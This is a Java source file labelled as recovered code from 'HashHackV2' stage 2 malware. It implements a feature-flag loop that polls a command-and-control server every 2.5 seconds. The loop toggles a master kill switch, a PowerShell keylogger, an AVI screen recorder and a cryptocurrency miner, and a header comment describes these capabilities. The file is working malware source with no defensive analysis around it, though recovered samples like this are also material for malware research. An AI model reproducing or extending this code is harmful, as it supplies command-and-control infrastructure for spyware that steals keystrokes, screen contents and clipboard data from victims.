package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 *
 * Live feature-flag channel. Polls GET api/feat?campaign=<id> every 2.5 s and
 * refreshes four volatile switches that the long-running modules consult:
 *
 *   master - global kill switch; Fs and ClipboardSync idle while false,
 *            Keylog kills its PowerShell process when false
 *   keylog - keylogger enable (needs master)
 *   record - AVI screen recorder enable (needs master)
 *   miner  - advisory flag; actual miner lifecycle is driven by api/s4
 */
final class Features {
    static final java.net.http.HttpClient HTTP = java.net.http.HttpClient.newBuilder()
            .connectTimeout(java.time.Duration.ofSeconds(5)).build();

    static volatile boolean master = true;
    static volatile boolean keylog = true;
    static volatile boolean record = false;
    static volatile boolean miner = false;

    private Features() {
    }

    static void loop(String c2, String campaign) {
        while (true) {
            try {
                String url = base(c2) + "api/feat?campaign=" + enc(campaign);
                String body = HTTP.send(java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                        .GET().timeout(java.time.Duration.ofSeconds(6)).build(),
                        java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                master = body.contains("\"master\":1");
                keylog = body.contains("\"keylog\":1");
                record = body.contains("\"record\":1");
                miner  = body.contains("\"miner\":1");
            } catch (Throwable ignored) {
            }
            try { Thread.sleep(2500); } catch (InterruptedException e) { return; }
        }
    }

    static String base(String c2) {
        return c2.endsWith("/") ? c2 : c2 + "/";
    }

    static String enc(String s) {
        return java.net.URLEncoder.encode(s == null ? "" : s, java.nio.charset.StandardCharsets.UTF_8);
    }
}
